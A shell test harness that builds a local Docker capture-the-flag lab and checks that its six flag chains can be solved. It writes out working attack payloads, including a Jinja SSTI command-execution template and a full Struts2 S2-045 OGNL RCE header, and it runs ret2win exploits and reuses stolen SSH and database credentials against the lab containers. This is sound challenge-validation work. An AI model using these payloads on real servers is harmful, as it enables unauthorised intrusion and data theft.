#!/bin/sh
# 本地“负载”验证台：不启动 CyberField 平台、不使用 Sysbox。
# 用单个 /24 桥接网络复刻题目寻址（各区 /28 内的 2/3 偏移原样保留），
# 按 HCL provisioner 顺序投放文件、执行 seed、启动进程，再逐条打通 6 条 flag 链；
# catalog / packer / vault 三道关卡按题面方式真实打（S2-045、两个 ret2win exploit）。
# 用法： sh tests/local_lab.sh            运行并写报告
#        sh tests/local_lab.sh --down     清理容器与网络
set -u
BUNDLE=$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)
LAB=${LAB:-cflab}
NET=${NET:-$LAB-net}
SUB=${SUB:-10.204.99}
IMG=${IMG:-cyberfield-logistics-runtime:v2}
SRC=$BUNDLE/sysbox/files
OUT=${OUT:-${TMPDIR:-/tmp}/cf-logistics-lab/report.txt}
mkdir -p "$(dirname "$OUT")"
NODES="portal orders artifact builder packer restore coredb audit decoy vault"
ALL="$NODES monitor catalog"
T0=$(date +%s)
ALL="$NODES monitor"
T0=$(date +%s)

flag() { printf '%s' "yunyi-lab/$1" | shasum -a 256 | cut -c1-64; }
derive() { python3 -c 'import hashlib,sys;print(hashlib.sha256(("yunyi-v1/"+sys.argv[2]+"\0"+sys.argv[1]).encode()).hexdigest())' "$1" "$2"; }

PORTAL_FLAG=$(flag portal); OFFICE_FLAG=$(flag office); BUILD_FLAG=$(flag build)
RECOVERY_FLAG=$(flag recovery); MONITOR_FLAG=$(flag monitor); AUDIT_FLAG=$(flag audit)

if [ "${1:-}" = "--down" ]; then
  for n in $ALL; do docker rm -f "$LAB-$n" >/dev/null 2>&1; done
  docker network rm "$NET" >/dev/null 2>&1
  echo "lab removed"; exit 0
fi

ip_of() { case $1 in
  portal) echo 2;; decoy) echo 3;; catalog) echo 4;; orders) echo 18;; monitor) echo 19;;
  artifact) echo 34;; builder) echo 35;; packer) echo 36;; restore) echo 50;;
  coredb) echo 66;; audit) echo 67;; vault) echo 68;; esac; }
decl_of() { case $1 in builder|coredb|monitor) echo 512;; *) echo 256;; esac; }

log() { printf '%s\n' "$*" | tee -a "$OUT"; }
pass=0; fail=0
check() { if printf '%s' "$3" | grep -q -- "$2"; then pass=$((pass+1)); log "PASS  $1"
  else fail=$((fail+1)); log "FAIL  $1  (got: $(printf '%s' "$3" | head -c 160 | tr '\n' ' '))"; fi; }

cat > ${TMPDIR:-/tmp}/cfpeak.py <<'PY'
import collections, os
RAW = os.environ['CFPEAK_RAW']
mx = collections.defaultdict(lambda: [0.0, 0.0])
for line in open(RAW):
    p = line.strip().split('|')
    if len(p) != 3:
        continue
    name, cpu, mem = p
    try:
        c = float(cpu.rstrip('%') or 0)
    except ValueError:
        c = 0.0
    raw = mem.split('/')[0].strip()
    v = float(''.join(ch for ch in raw if ch.isdigit() or ch == '.') or 0)
    if 'GiB' in raw:
        v *= 1024
    elif 'KiB' in raw:
        v /= 1024
    mx[name][0] = max(mx[name][0], c)
    mx[name][1] = max(mx[name][1], v)
for n in sorted(mx):
    print('%-9s %6.1f%%  %7.1f MiB' % (n.replace('cflab-', ''), mx[n][0], mx[n][1]))
PY

: > "$OUT"
for n in $ALL; do docker rm -f "$LAB-$n" >/dev/null 2>&1; done
docker network rm "$NET" >/dev/null 2>&1
docker network create --subnet "$SUB.0/24" "$NET" >/dev/null || exit 1

start_node() {
  echo "$(date +%s)" > "${TMPDIR:-/tmp}/cflab-$LAB-t0-$1"
  if [ "$1" = monitor ]; then
    docker run -d --name "$LAB-$1" --network "$NET" --ip "$SUB.$(ip_of "$1")" \
      -e GF_SERVER_HTTP_ADDR=0.0.0.0 -e GF_ANALYTICS_REPORTING_ENABLED=false \
      -e GF_ANALYTICS_CHECK_FOR_UPDATES=false "${2:-$IMG}" >/dev/null
  elif [ "$1" = catalog ]; then
    docker run -d --name "$LAB-$1" --network "$NET" --ip "$SUB.$(ip_of "$1")" \
      docker.1ms.run/vulhub/struts2:2.3.30 >/dev/null
  else
    docker run -d --name "$LAB-$1" --network "$NET" --ip "$SUB.$(ip_of "$1")" "$IMG" >/dev/null
  fi
}

provision() { # provision <name> <role> [-e K=V ...]
  n=$1; role=$2; shift 2
  for f in service.py runner.py seed.py start.sh; do
    docker cp "$SRC/$f" "$LAB-$n:/opt/scenario/$f" >/dev/null
  done
  if [ "$n" = restore ]; then
    docker cp "$SRC/recovery-snapshot.sh" "$LAB-$n:/usr/local/sbin/recovery-snapshot" >/dev/null
    docker exec "$LAB-$n" chmod 755 /usr/local/sbin/recovery-snapshot
  fi
  docker exec -e ROLE="$role" "$@" "$LAB-$n" python3 /opt/scenario/seed.py
}

wait_http() {
  i=0
  while [ $i -lt 120 ]; do
    if docker exec "$LAB-$1" curl -fsS "http://127.0.0.1:$2$3" >/dev/null 2>&1; then
      log "$(printf '%-9s ready in %ss' "$1" $(( $(date +%s) - $(cat "${TMPDIR:-/tmp}/cflab-$LAB-t0-$1") )))"; return 0
    fi; sleep 2; i=$((i+2))
  done
  log "TIMEOUT $1"; return 1
}

wait_monitor() {
  i=0
  while [ $i -lt 120 ]; do
    if docker exec "$LAB-monitor" wget -qO- http://127.0.0.1:3000/api/health 2>/dev/null | grep -q database; then
      log "$(printf '%-9s ready in %ss' monitor $(( $(date +%s) - $(cat "${TMPDIR:-/tmp}/cflab-$LAB-t0-monitor") )))"; return 0
    fi; sleep 2; i=$((i+2))
  done
  log "TIMEOUT monitor"; return 1
}

log "== start 12 nodes (amd64 image on $(docker version --format '{{.Server.Arch}}') host) =="
for n in $NODES; do start_node "$n"; done
start_node monitor docker.1ms.run/vulhub/grafana:8.2.6
start_node catalog
rm -f ${TMPDIR:-/tmp}/cfpeak.raw ${TMPDIR:-/tmp}/cfpeak.stop
( while [ ! -f ${TMPDIR:-/tmp}/cfpeak.stop ]; do
    docker stats --no-stream --format '{{.Name}}|{{.CPUPerc}}|{{.MemUsage}}' 2>/dev/null | grep "^$LAB-" >> ${TMPDIR:-/tmp}/cfpeak.raw
    sleep 4
  done ) &
SAMPLER=$!

PT=$(date +%s)
provision portal portal \
  -e PORTAL_FLAG="$PORTAL_FLAG" -e BUILD_SEED="$BUILD_FLAG" \
  -e CATALOG_IP="$SUB.4" -e ARTIFACT_IP="$SUB.34" -e MONITOR_IP="$SUB.19" -e DECOY_IP="$SUB.3"
provision orders orders -e OFFICE_FLAG="$OFFICE_FLAG"
provision artifact artifact -e BUILD_SEED="$BUILD_FLAG"
provision packer packer -e BUILD_SEED="$BUILD_FLAG"
provision builder builder -e BUILD_FLAG="$BUILD_FLAG" -e RECOVERY_SEED="$RECOVERY_FLAG" \
  -e ARTIFACT_IP="$SUB.34" -e RESTORE_IP="$SUB.50"
provision restore restore -e RECOVERY_FLAG="$RECOVERY_FLAG" -e AUDIT_SEED="$AUDIT_FLAG" \
  -e COREDB_IP="$SUB.66" -e VAULT_IP="$SUB.68"
provision coredb coredb -e AUDIT_SEED="$AUDIT_FLAG" -e RESTORE_IP="$SUB.50"
provision audit audit -e AUDIT_FLAG="$AUDIT_FLAG" -e OFFICE_SEED="$OFFICE_FLAG"
provision decoy decoy -e DECOY_SEED="$PORTAL_FLAG"
provision vault vault -e AUDIT_SEED="$AUDIT_FLAG" -e AUDIT_IP="$SUB.67"
docker exec -e S="$OFFICE_FLAG" -e O="$SUB.18" "$LAB-catalog" /bin/sh -c \
  "(printf 'yunyi-v1/office-reader'; printf '\0'; printf '%s' \"\$S\") > /tmp/seed && \
   tok=\$(sha256sum /tmp/seed | cut -d' ' -f1) && \
   printf '{\"orders_url\":\"http://%s:8080\",\"office_token\":\"%s\"}\n' \"\$O\" \"\$tok\" > /opt/catalog/office.json"
docker exec -e F="$MONITOR_FLAG" "$LAB-monitor" sh -c 'printf "%s" "$F" > /var/lib/grafana/monitor-flag && chmod 644 /var/lib/grafana/monitor-flag' || true
log "$(printf '%-9s seeded in %ss' all $(( $(date +%s) - PT )))"

log "== readiness (same probes as the HCL check blocks) =="
wait_http portal 8080 /healthz; wait_http orders 8080 /healthz; wait_http artifact 8080 /healthz
wait_http audit 8080 /healthz; wait_http decoy 8080 /healthz; wait_monitor
wait_http packer 8080 /healthz; wait_http vault 8080 /healthz; wait_http catalog 8080 /
i=0; while [ $i -lt 120 ]; do docker exec "$LAB-builder" test -f /srv/node/heartbeat >/dev/null 2>&1 && break; sleep 2; i=$((i+2)); done
docker exec "$LAB-builder" sh -c 'find /srv/node/heartbeat -mmin -1 | grep -q .' >/dev/null 2>&1 && log "$(printf '%-9s heartbeat ok' builder)"
i=0; while [ $i -lt 120 ]; do docker exec "$LAB-restore" sh -c 'pgrep -x sshd >/dev/null && test -s /root/recovery-access.json' >/dev/null 2>&1 && break; sleep 2; i=$((i+2)); done
docker exec "$LAB-restore" pgrep -x sshd >/dev/null 2>&1 && log "$(printf '%-9s sshd ok' restore)"
docker exec "$LAB-coredb" runuser -u postgres -- psql -d recovery -Atc 'SELECT count(*) FROM reconciliation' >/dev/null 2>&1 && log "$(printf '%-9s psql ok' coredb)"
log "$(printf '%-9s all-ready at +%ss' stack $(( $(date +%s) - T0 )))"

log "== flag chain =="
m=$(docker exec "$LAB-portal" curl -fsS http://127.0.0.1:8080/assets/app.js.map)
check "portal sourcemap exposes /api/label/preview" "api/label/preview" "$m"
r=$(docker exec "$LAB-portal" curl -fsS -X POST -H 'Content-Type: application/json' \
     -d '{"template":"{{ 7*7 }}"}' http://127.0.0.1:8080/api/label/preview)
check "portal SSTI arithmetic" '"preview": "49"' "$r"
r=$(docker exec "$LAB-portal" curl -fsS -X POST -H 'Content-Type: application/json' \
     -d '{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /srv/node/portal-flag\").read() }}"}' \
     http://127.0.0.1:8080/api/label/preview)
check "portal-flag via SSTI" "$PORTAL_FLAG" "$r"

dec=$(docker exec "$LAB-portal" curl -fsS http://$SUB.3:8080/)
check "decoy serves non-scoring demo" '"mode": "demo"' "$dec"
DECOY_FLAG=$(printf '%s' "$dec" | python3 -c 'import json,sys;print(json.load(sys.stdin)["flag"])')
if [ "$DECOY_FLAG" != "$PORTAL_FLAG" ] && [ "${#DECOY_FLAG}" -eq 64 ]; then pass=$((pass+1)); log "PASS  decoy flag is a distinct 64-hex value"
else fail=$((fail+1)); log "FAIL  decoy flag is not a scoring value"; fi

READ_TOK=$(docker exec "$LAB-portal" python3 -c 'import json;print(json.load(open("/srv/node/integration.json"))["read_token"])')
OGNL='%{(#_="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context["com.opensymphony.xwork2.ActionContext.container"]).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd="cat /opt/catalog/office.json").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd.exe","/c",#cmd}:{"/bin/bash","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}'
cat_json=$(docker exec "$LAB-portal" curl -s -H "Content-Type: $OGNL" http://$SUB.4:8080/)
check "catalog S2-045 reaches office credential" "office_token" "$cat_json"
OFFICE_TOK=$(printf '%s' "$cat_json" | python3 -c 'import json,sys;print(json.load(sys.stdin)["office_token"])')
r=$(docker exec "$LAB-portal" curl -fsS -H "Authorization: Bearer $OFFICE_TOK" http://$SUB.18:8080/api/tickets/1041)
check "office-flag via IDOR ticket 1041" "$OFFICE_FLAG" "$r"
APPROVAL=$(printf '%s' "$r" | python3 -c 'import json,sys;print(json.load(sys.stdin)["approval_token"])')

check "artifact repo rejects anonymous read" "401" "$(docker exec "$LAB-portal" curl -s -o /dev/null -w '%{http_code}' http://$SUB.34:8080/repos/dispatch.git/info/refs)"
docker exec "$LAB-portal" sh -c "rm -rf /tmp/repo && git -c http.extraHeader='Authorization: Bearer $READ_TOK' clone -q http://$SUB.34:8080/repos/dispatch.git /tmp/repo" >/dev/null 2>&1
h=$(docker exec "$LAB-portal" git -C /tmp/repo show HEAD:handover.md 2>/dev/null)
check "artifact handover points at packer" "packer" "$h"
check "artifact HEAD tree is redacted" "PUBLISH_TOKEN=REDACTED" "$(docker exec "$LAB-portal" sh -c 'cat /tmp/repo/publish.env')"
docker cp "$BUNDLE/build/exploits/packer_exploit.py" "$LAB-portal:/tmp/packer_exploit.py" >/dev/null
pk=$(docker exec "$LAB-portal" python3 /tmp/packer_exploit.py http://$SUB.36:8080)
check "packer inspector overflow reveals publisher token" "pack-token: " "$pk"
PUB_TOK=$(printf '%s' "$pk" | sed -n 's/.*pack-token: \([0-9a-f]\{64\}\).*/\1/p' | head -1)

docker exec "$LAB-artifact" sh -c 'rm -rf /tmp/rel && mkdir -p /tmp/rel/app && printf "{\"project\":\"dispatch\",\"version\":\"lab-1\"}" > /tmp/rel/manifest.json && printf "lab shipment\n" > /tmp/rel/app/dispatch.txt && tar czf /tmp/rel.tgz -C /tmp/rel manifest.json app/dispatch.txt'
docker exec "$LAB-artifact" curl -fsS -X POST -H "Authorization: Bearer $PUB_TOK" -H 'Content-Type: application/gzip' --data-binary @/tmp/rel.tgz http://127.0.0.1:8080/api/releases >/dev/null
sleep 6
d=$(docker exec "$LAB-artifact" curl -fsS -H "Authorization: Bearer $READ_TOK" http://127.0.0.1:8080/api/builds/latest)
check "legacy importer ran trusted hook" "lab shipment" "$d"

s=$(docker exec "$LAB-builder" ssh -i /srv/runner/.ssh/recovery_key -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 restore@$SUB.50 'id -un' 2>&1)
check "restore ssh accepts builder key" "restore" "$s"
sudoers=$(docker exec "$LAB-restore" sh -c 'sudo -l -U restore 2>&1 | tail -3')
check "sudo wrapper whitelist" "recovery-snapshot" "$sudoers"

DBPASS=$(docker exec "$LAB-restore" python3 -c 'import json;print(json.load(open("/root/recovery-access.json"))["database"]["password"])')
DATA_TOK=$(docker exec "$LAB-restore" sh -c "PGPASSWORD='$DBPASS' psql -h $SUB.66 -U reconcile_ro -d recovery -Atc 'SELECT data_token FROM reconciliation'")
EXPECT_DB=$(derive "$AUDIT_FLAG" database-evidence)
check "coredb data_token matches generation" "$EXPECT_DB" "$DATA_TOK"
check "portal DB login rejected by pg_hba" "no pg_hba.conf entry" \
  "$(docker exec "$LAB-portal" sh -c "PGPASSWORD='$DBPASS' psql -h $SUB.66 -U reconcile_ro -d recovery -Atc 'select 1'" 2>&1)"

docker cp "$BUNDLE/build/exploits/vault_exploit.py" "$LAB-restore:/tmp/vault_exploit.py" >/dev/null
vj=$(docker exec "$LAB-restore" python3 /tmp/vault_exploit.py http://$SUB.68:8080)
check "vault helper ret2win reveals audit credential" "audit_token" "$vj"
AUDIT_TOK=$(printf '%s' "$vj" | python3 -c 'import sys,json;s=sys.stdin.read();print(json.loads(s[s.rfind("{"):])["audit_token"])')
r=$(docker exec "$LAB-restore" curl -s -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $AUDIT_TOK" -H 'Content-Type: application/json' -d '{"receipt":"x"}' http://$SUB.67:8080/api/export)
check "audit export without reconcile returns 428" "428" "$r"
CASEID=$(docker exec "$LAB-audit" python3 -c 'import sys;sys.path.insert(0,"/opt/scenario");from service import CASE_ID;print(CASE_ID)')
rc=$(docker exec "$LAB-restore" curl -fsS -X POST -H "Authorization: Bearer $AUDIT_TOK" -H 'Content-Type: application/json' \
     -d "{\"case\":\"$CASEID\",\"approval_token\":\"$APPROVAL\",\"data_token\":\"$DATA_TOK\"}" http://$SUB.67:8080/api/reconcile)
RC=$(printf '%s' "$rc" | python3 -c 'import json,sys;print(json.load(sys.stdin)["receipt"])')
e=$(docker exec "$LAB-restore" curl -fsS -X POST -H "Authorization: Bearer $AUDIT_TOK" -H 'Content-Type: application/json' -d "{\"receipt\":\"$RC\"}" http://$SUB.67:8080/api/export)
check "audit-flag after ordered export" "$AUDIT_FLAG" "$e"
check "audit receipt is single-use" "428" "$(docker exec "$LAB-restore" curl -s -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $AUDIT_TOK" -H 'Content-Type: application/json' -d "{\"receipt\":\"$RC\"}" http://$SUB.67:8080/api/export)"

check "monitor grafana health" "database" "$(docker exec "$LAB-monitor" sh -c 'wget -qO- http://127.0.0.1:3000/api/health')"
check "monitor-flag readable (644)" "$MONITOR_FLAG" "$(docker exec "$LAB-monitor" sh -c 'cat /var/lib/grafana/monitor-flag')"
check "restore-flag root-only" "$RECOVERY_FLAG" "$(docker exec "$LAB-restore" sh -c 'stat -c %a /root/recovery-flag; cat /root/recovery-flag' | tail -1)"
chk=$(docker exec "$LAB-restore" sh -c 'stat -c %a /root/recovery-flag')
check "restore-flag mode 600" "600" "$chk"

touch ${TMPDIR:-/tmp}/cfpeak.stop; wait "$SAMPLER" 2>/dev/null
log "$(printf '%-9s chain done at +%ss' stack $(( $(date +%s) - T0 )))"

log ""
log "== idle resource (docker stats --no-stream) =="
printf '%-9s %-8s %-24s %-7s %s\n' node cpu mem pct decl > ${TMPDIR:-/tmp}/cfstats.$LAB.txt
docker stats --no-stream --format '{{.Name}}|{{.CPUPerc}}|{{.MemUsage}}|{{.MemPerc}}' | grep "^$LAB-" | sort | while IFS='|' read -r name cpu mem pct; do
  short=${name#$LAB-}
  printf '%-9s %-8s %-24s %-7s %sM\n' "$short" "$cpu" "$mem" "$pct" "$(decl_of "$short")" >> ${TMPDIR:-/tmp}/cfstats.$LAB.txt
done
tee -a "$OUT" < ${TMPDIR:-/tmp}/cfstats.$LAB.txt

log ""
log "== peak resource during boot + chain (4s samples) =="
CFPEAK_RAW=${TMPDIR:-/tmp}/cfpeak.raw python3 ${TMPDIR:-/tmp}/cfpeak.py | tee -a "$OUT"

log ""
log "== image payload =="
for i in "$IMG" ghcr.io/pku-asal/frrouting/frr:latest docker.1ms.run/vulhub/grafana:8.2.6 docker.1ms.run/vulhub/struts2:2.3.30; do
  docker image inspect "$i" --format '{{index .RepoTags 0}} {{.Architecture}} {{.Size}} B' 2>/dev/null | tee -a "$OUT"
done

tot=$(docker stats --no-stream --format '{{.Name}}|{{.MemUsage}}' | grep "^$LAB-" | awk -F'|' '{split($2,a," "); v=a[1]; if (v ~ /MiB/) {sub("MiB","",v); s+=v} else if (v ~ /GiB/) {sub("GiB","",v); s+=v*1024}} END{printf "%.0f", s}')
pk=$(CFPEAK_RAW=${TMPDIR:-/tmp}/cfpeak.raw python3 ${TMPDIR:-/tmp}/cfpeak.py | awk '{gsub("MiB","",$3); s+=$3} END{printf "%.0f", s}')
log ""
log "TOTAL idle memory: ${tot} MiB / peak ${pk} MiB across 9 nodes (declared caps sum: 3072 MiB)"
log "RESULT: $pass passed, $fail failed"
log ""
log "teardown: sh $0 --down"
[ "$fail" -eq 0 ]
